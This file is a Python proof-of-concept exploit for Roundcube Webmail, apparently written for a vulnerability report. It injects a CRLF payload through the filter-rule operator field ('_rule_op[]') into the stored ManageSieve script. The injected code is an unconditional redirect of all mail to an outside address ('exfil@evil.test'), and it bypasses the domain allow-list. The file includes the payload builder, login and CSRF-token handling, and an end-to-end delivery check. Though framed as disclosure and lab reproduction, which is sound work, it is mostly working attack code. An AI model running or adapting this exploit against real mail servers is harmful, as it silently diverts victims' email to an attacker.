#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Requirements: python3 (3.8+).  Third-party: requests  [pip install requests].  Everything else is stdlib.
"""
Roundcube Webmail -- Sieve script injection through the filter-rule operator
(`_rule_op[]`), i.e. `$test['type']`, in the ManageSieve serializer.

    CWE-93 -> CWE-74 + CWE-863 (bypass of the server-side `managesieve_domains`
    allow-list that the normal form path enforces)

Self-contained PoC -- no imports from any other file.  Reproduces, end to end:

  [C] CONTROL  a `redirect` submitted through the ordinary filters form is
               rewritten by the server into the allow-listed domain
               -> proves the domain gate really exists on the form path;
  [A] ATTACK   the SAME redirect smuggled inside the *operator* field survives
               verbatim, becomes a top-level, unconditional Sieve statement,
               and lands in the script the mail server compiles
               -> proves the gate is bypassed and arbitrary Sieve is injected;
  [B] E2E      (optional) a real message delivered to the mailbox is relayed to
               the attacker's address and never reaches the local INBOX.

Verification status
  This file is the standalone form of the PoC that produced the recorded run
  quoted in REPORT.md section 10 (official Roundcube 1.7.4, nginx -> php-fpm ->
  ManageSieve -> Dovecot/pigeonhole -> LMTP).  The payload and every assertion
  are unchanged; the helper class that used to live in a separate lab module has
  been inlined so this file runs on its own.

Preconditions to reproduce
  1. `managesieve` is in $config['plugins'] and a ManageSieve backend is up.
  2. One valid mailbox account (used with --user-address / --password).
  3. Admin-side `managesieve_domains` = the allow-list you want to bypass
     (default below assumes the lab's "lab.local").
  4. To use oracle A/C you need shell access to the container that runs the
     mail server (to read the stored script).  Pass --container / --sieve-file.
  5. Oracle B additionally needs the MTA to deliver to the victim and to relay
     --evil's domain somewhere observable (see --mail-test / --sink-*).

Footprint: it backs up the account's stored Sieve script first and restores it
byte-for-byte at the end (the injected rule cannot be deleted through the web UI).

Usage
  python3 poc.py                                  # A + C, lab defaults
  python3 poc.py --mail-test                       # also run the end-to-end legs
  python3 poc.py --url http://127.0.0.1:8083 --smtp-port 1028 --container rcprod2-mail
  python3 poc.py --help
"""
import argparse
import imaplib
import os
import re
import smtplib
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time

import requests

try:
    requests.packages.urllib3.disable_warnings()          # noqa: E402
except Exception:
    pass


# --------------------------------------------------------------------------- #
#  web session
# --------------------------------------------------------------------------- #
class Webmail:
    def __init__(self, base, user, password):
        self.base = base.rstrip("/")
        self.user = user
        self.password = password
        self.s = requests.Session()
        self.s.verify = False
        self.token = None

    def _token_from(self, text):
        m = (re.search(r'"request_token":"([^"]+)"', text)
             or re.search(r'name="_token"\s+value="([^"]+)"', text))
        if m:
            self.token = m.group(1)
        return self.token

    def get(self, path, **kw):
        kw.setdefault("timeout", 30)
        r = self.s.get(self.base + path, **kw)
        self._token_from(r.text)
        return r

    def post(self, path, data=None, **kw):
        data = dict(data or {})
        if self.token:
            data.setdefault("_token", self.token)
        kw.setdefault("timeout", 30)
        r = self.s.post(self.base + path, data=data, **kw)
        self._token_from(r.text)
        return r

    def login(self):
        self.get("/")
        r = self.post("/?_task=login", {
            "_token": self.token, "_task": "login", "_action": "login",
            "_timezone": "_default_", "_url": "",
            "_user": self.user, "_pass": self.password,
        }, allow_redirects=True)
        return r

    def logged_in(self):
        return '"task":"mail"' in self.get("/?_task=mail").text


# --------------------------------------------------------------------------- #
#  container helper
# --------------------------------------------------------------------------- #
class Shell:
    def __init__(self, container):
        self.container = container

    def run(self, cmd):
        if not self.container:
            return ""
        p = subprocess.run(["docker", "exec", self.container, "sh", "-c", cmd],
                           capture_output=True, text=True)
        return p.stdout

    def read(self, path):
        return self.run(f"cat {path} 2>/dev/null")

    def write(self, path, content):
        """Write via a temp copy inside the container (no quoting hazards)."""
        tmp = f"/tmp/.poc17.{os.getpid()}.{int(time.time())}"
        here = tempfile.NamedTemporaryFile("w", delete=False)
        here.write(content)
        here.close()
        try:
            subprocess.run(["docker", "cp", here.name,
                            f"{self.container}:{tmp}"], check=True,
                           capture_output=True)
            self.run(f"cp {tmp} {path}; rm -f {tmp}")
        finally:
            os.unlink(here.name)


# --------------------------------------------------------------------------- #
#  mail helpers
# --------------------------------------------------------------------------- #
def send_raw(host, port, sender, recipient, raw):
    s = smtplib.SMTP(host, port, timeout=20)
    try:
        s.sendmail(sender, [recipient], raw)
    finally:
        try:
            s.quit()
        except Exception:
            pass


def _tls():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


def imap_subjects(host, port, addr, pw, mailbox="INBOX", n=5):
    M = imaplib.IMAP4(host, port)
    try:
        M.starttls(_tls())
    except Exception:
        pass
    M.login(addr, pw)
    try:
        typ, data = M.select(mailbox, readonly=True)
        if typ != "OK":
            return []
        typ, data = M.uid("search", None, "ALL")
        uids = data[0].split() if data and data[0] else []
        out = []
        for u in uids[-n:]:
            typ, hdr = M.uid("fetch", u, "(BODY[HEADER.FIELDS (SUBJECT)])")
            if hdr and hdr[0]:
                out.append(hdr[0][1].decode("utf-8", "replace"))
        return out
    finally:
        try:
            M.logout()
        except Exception:
            pass


class SmtpSink(threading.Thread):
    """Minimal SMTP listener: records every MAIL FROM / RCPT TO / DATA line."""

    daemon = True

    def __init__(self, host, port):
        super().__init__()
        self.host, self.port = host, port
        self.lines = []
        self.srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind((host, port))
        self.srv.listen(5)
        self.srv.settimeout(1.0)
        self._stop = False

    def run(self):
        while not self._stop:
            try:
                conn, _ = self.srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            with conn:
                conn.settimeout(3)
                conn.sendall(b"220 sink ESMTP\r\n")
                buf = b""
                while not self._stop:
                    try:
                        chunk = conn.recv(4096)
                    except socket.timeout:
                        break
                    if not chunk:
                        break
                    buf += chunk
                    for line in buf.split(b"\r\n")[:-1]:
                        t = line.decode("utf-8", "replace")
                        self.lines.append(t)
                        u = t.upper()
                        if u.startswith("EHLO") or u.startswith("HELO"):
                            conn.sendall(b"250 ok\r\n")
                        elif u.startswith("MAIL FROM"):
                            conn.sendall(b"250 ok\r\n")
                        elif u.startswith("RCPT TO"):
                            conn.sendall(b"250 ok\r\n")
                        elif u == "DATA":
                            conn.sendall(b"354 go\r\n")
                        elif u == "QUIT":
                            conn.sendall(b"221 bye\r\n")
                        elif t == ".":
                            conn.sendall(b"250 queued\r\n")
                        else:
                            conn.sendall(b"250 ok\r\n")
                    buf = buf.split(b"\r\n")[-1]

    def stop(self):
        self._stop = True
        try:
            self.srv.close()
        except Exception:
            pass


# --------------------------------------------------------------------------- #
#  managesieve plumbing (as the web app itself uses it)
# --------------------------------------------------------------------------- #
def save_filter(web, fields):
    r = web.post("/?_task=settings&_action=plugin.managesieve-save", data=fields)
    m = re.findall(r'managesieve_updatelist\("add",\s*(\{[^}]*\})', r.text)
    return r.status_code, (m[0] if m else "(no updatelist reply)"), r.text


def delete_filter(web, fid):
    return web.post("/?_task=settings&_action=plugin.managesieve-action",
                    data={"_act": "delete", "_fid": fid})


def listed_fids(web):
    html = web.get("/?_task=settings&_action=plugin.managesieve").text
    return sorted(set(re.findall(r'"id":\s*(\d+)', html)))


def build_payload(evil):
    """The operator value.  Lands between 'header :' and ' "Subject" "TARGET"'.

    Emitted shape:  if header :<TYPE> "Subject" "<target>"{  fileinto "INBOX"; stop; }
    so <TYPE> =
        contains "A" "B" { stop; }\\r\\nif true { redirect "EVIL"; stop; }\\r\\nif true #
    yields
        if header :contains "A" "B" { stop; }
        if true { redirect "EVIL"; stop; }        <- injected, top level, unconditional
        if true # "Subject" "no-match-xyz"        <- '#' comments out Roundcube's own tail
        {
        fileinto "INBOX";
        stop;
        }
    """
    return ('contains "A" "B" { stop; }\r\n'
            f'if true {{ redirect "{evil}"; stop; }}\r\n'
            'if true #')


# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", default=os.environ.get("RC_WEB", "http://127.0.0.1:8080"))
    ap.add_argument("--user-address", default="mallory@lab.local")
    ap.add_argument("--password", default="Mallory123!")
    ap.add_argument("--container", default="rclab-mail",
                    help="mail-server container; empty string disables filesystem oracle")
    ap.add_argument("--sieve-file", default="/var/vmail/lab.local/mallory/sieve/roundcube.sieve")
    ap.add_argument("--dovecot-log", default="/var/log/dovecot.log")
    ap.add_argument("--evil", default="exfil@evil.test",
                    help="external address injected by the payload")
    ap.add_argument("--allow-domain", default="lab.local",
                    help="the domain the deployment's managesieve_domains permits")
    # optional end-to-end leg
    ap.add_argument("--mail-test", action="store_true",
                    help="also deliver a message and check the relay/local-INBOX oracles")
    ap.add_argument("--smtp-host", default=os.environ.get("RC_SMTP_HOST", "127.0.0.1"))
    ap.add_argument("--smtp-port", type=int, default=int(os.environ.get("RC_SMTP_PORT", "1025")))
    ap.add_argument("--imap-host", default=os.environ.get("RC_IMAP_HOST", "127.0.0.1"))
    ap.add_argument("--imap-port", type=int, default=int(os.environ.get("RC_IMAP_PORT", "1143")))
    ap.add_argument("--sink-addr", default="0.0.0.0:2525",
                    help="host:port for the optional SMTP sink (or 'off')")
    ap.add_argument("--keep", action="store_true",
                    help="do NOT restore the account's original Sieve script (leave the PoC rule)")
    args = ap.parse_args()

    uniq = str(int(time.time()))
    sh = Shell(args.container)
    web = Webmail(args.url, args.user_address, args.password)

    if not args.sieve_file:
        local, domain = args.user_address.split("@", 1)
        args.sieve_file = f"/var/vmail/{domain}/{local}/sieve/roundcube.sieve"

    print(f"[*] target            : {args.url}  as {args.user_address}")
    print(f"[*] stored script      : {args.container}:{args.sieve_file}")
    print(f"[*] payload redirects to: {args.evil}")
    print(f"[*] run id             : {uniq}\n")

    # ---- 0. log in, back up the stored script -------------------------------
    web.login()
    if not web.logged_in():
        print("[!] login failed -- check --user-address/--password/--url")
        return 2
    print(f"[0] authenticated")

    original = sh.read(args.sieve_file)
    if args.container and not original and not sh.run(f"test -e {args.sieve_file} && echo yes"):
        print(f"[!] could not read {args.sieve_file} in container {args.container!r}; "
              f"pass --sieve-file/--container.  Continuing with A/C only.")
    backup = tempfile.NamedTemporaryFile("w", suffix=".sieve", delete=False)
    backup.write(original)
    backup.close()
    print(f"[0] backed up stored script ({len(original)} bytes) -> {backup.name}")
    print(f"[0] script before: {original.strip()!r}\n")

    payload = build_payload(args.evil)
    result = {"ctl_forced": False, "injected": False, "evil_in_script": False}

    try:
        # -------------------------------------------------- C. control leg ----
        ctl_mailbox = "x@lab.local"          # <- what a *legitimate* redirect becomes
        code, reply, _ = save_filter(web, {
            "_name": "ctl-form-" + uniq, "_fid": "", "_join": "allof", "_enabled": "1",
            "_header[0]": "Subject", "_rule_op[0]": "contains", "_rule_target[0]": "ctrl",
            "_action_type[0]": "redirect", "_action_target[0]": "x",
            "_action_target_domain[0]": "evil.test",
        })
        ctl_script = sh.read(args.sieve_file)
        forced = (ctl_mailbox in ctl_script) and ("evil.test" not in ctl_script)
        result["ctl_forced"] = forced
        print(f"[C] CONTROL (redirect submitted through the FORM, domain 'evil.test')"
              f" -> HTTP {code}")
        for line in ctl_script.splitlines():
            print("    |", line)
        print(f"    server-side domain gate rewrote it to the allow-list : {forced}")
        print(f"    (if False, the deployment has no managesieve_domains "
              f"restriction -> the bypass claim is weaker, but injection stands)")
        m = re.search(r'"id":\s*(\d+)', reply)
        if m:
            delete_filter(web, m.group(1))

        # --------------------------------------------------- A. attack leg ----
        code, reply, r_text = save_filter(web, {
            "_name": "sieve-type-inj-" + uniq, "_fid": "", "_join": "", "_enabled": "1",
            "_header[0]": "Subject", "_rule_op[0]": payload, "_rule_target[0]": "no-match-xyz",
            "_action_type[0]": "fileinto", "_action_mailbox[0]": "INBOX",
        })
        script = sh.read(args.sieve_file)
        injected = f'redirect "{args.evil}";' in script and "if true #" in script
        result["injected"] = injected
        result["evil_in_script"] = args.evil in script
        print(f"\n[A] ATTACK (operator carries CRLF) -> HTTP {code}  {reply}")
        print(f"    _rule_op[0] = {payload!r}")
        print("    ---- stored Sieve script (this is what pigeonhole compiles) ----")
        for line in script.splitlines():
            print("    |", line)
        print(f"    injected top-level statement present  : {injected}")

        # ------------------------------------------------------ B. end to end --
        relayed, local_hit = None, None
        if args.mail_test:
            sink = None
            if args.sink_addr != "off":
                h, _, p = args.sink_addr.partition(":")
                sink = SmtpSink(h or "0.0.0.0", int(p or 2525))
                sink.start()
                print(f"\n[B] SMTP sink listening on {args.sink_addr} "
                      f"(point your MTA's transport for '{args.evil.split('@')[-1]}' at it)")

            subj = f"poc17-{uniq}"
            raw = (f"From: attacker@evil.test\r\nTo: {args.user_address}\r\n"
                   f"Subject: {subj}\r\nMIME-Version: 1.0\r\n"
                   f"Content-Type: text/plain\r\n\r\nboom\r\n")
            send_raw(args.smtp_host, args.smtp_port, args.user_address,
                     args.user_address, raw)
            time.sleep(6)                    # pigeonhole runs the script on delivery

            log = sh.run(f"grep -a 'redirect action' {args.dovecot_log} 2>/dev/null | tail -3")
            subs = imap_subjects(args.imap_host, args.imap_port,
                                 args.user_address, args.password)
            local_hit = any(subj in s for s in subs)
            rcpts = []
            if sink:
                sink.stop()
                rcpts = [l for l in sink.lines if l.upper().startswith("RCPT TO")]
            relayed = bool(rcpts) or (args.evil in log)
            print("[B] dovecot / pigeonhole log ('redirect action' lines):")
            for l in log.strip().splitlines():
                print("    ", l)
            print(f"[B] SMTP sink RCPT TO lines seen : {rcpts}")
            print(f"[B] victim's local INBOX contains the test mail : {local_hit} "
                  f"(expected False: 'stop' ran)")

        # ----------------------------------------------------------- verdict --
        print("\n" + "=" * 76)
        print(f"  A  injected Sieve statement in the STORED script : "
              f"{'YES' if result['injected'] else 'no'}")
        print(f"     (it contains the attacker redirect to {args.evil}: "
              f"{'YES' if result['evil_in_script'] else 'no'})")
        print(f"  C  form-driven redirect forced to allow-list    : "
              f"{'YES' if result['ctl_forced'] else 'no'}")
        if args.mail_test:
            print(f"  B  mail relayed to {args.evil:<24}: {'YES' if relayed else 'no'}")
            print(f"     mail absent from the local INBOX            : "
                  f"{'YES' if local_hit is False else 'NO'}")
        print("=" * 76)
        ok = result["injected"] and result["evil_in_script"]
        print("VERDICT:", "SIEVE SCRIPT INJECTION PROVEN" if ok
              else "not reproduced -- check the preconditions")
        return 0 if ok else 1

    finally:
        if not args.keep:
            # the injected rule cannot be removed through the web UI, so restore the file
            for fid in listed_fids(web):
                try:
                    delete_filter(web, fid)
                except Exception:
                    pass
            if original or args.container:
                sh.write(args.sieve_file, original)
            now = sh.read(args.sieve_file)
            print(f"\n[*] restored stored script ({len(now)} bytes); "
                  f"attacker marker still present: {args.evil in now}")
        os.unlink(backup.name)


if __name__ == "__main__":
    sys.exit(main())
